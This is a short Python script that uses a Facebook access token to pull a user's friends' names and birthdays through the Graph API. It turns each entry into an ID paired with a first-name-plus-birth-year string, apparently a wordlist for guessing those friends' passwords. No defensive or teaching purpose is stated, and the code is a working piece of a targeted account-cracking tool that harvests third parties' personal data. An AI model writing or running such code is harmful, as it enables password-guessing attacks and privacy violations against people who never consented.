import json
from requests import get

token = open('token.txt').read().strip()

def birthday_wordlist(idx):
    a = get('https://graph.facebook.com/{}/friends?fields=name,birthday&access_token={}'.format(idx, token))
    out = []
    for i in json.loads(a.content)['data']:
        if 'birthday' in i and len(i['birthday']) == 10:
            out.append("{}|{}".format(i['id'], i['name'].split()[0] + i['birthday'].split("/")[2]))
    return out
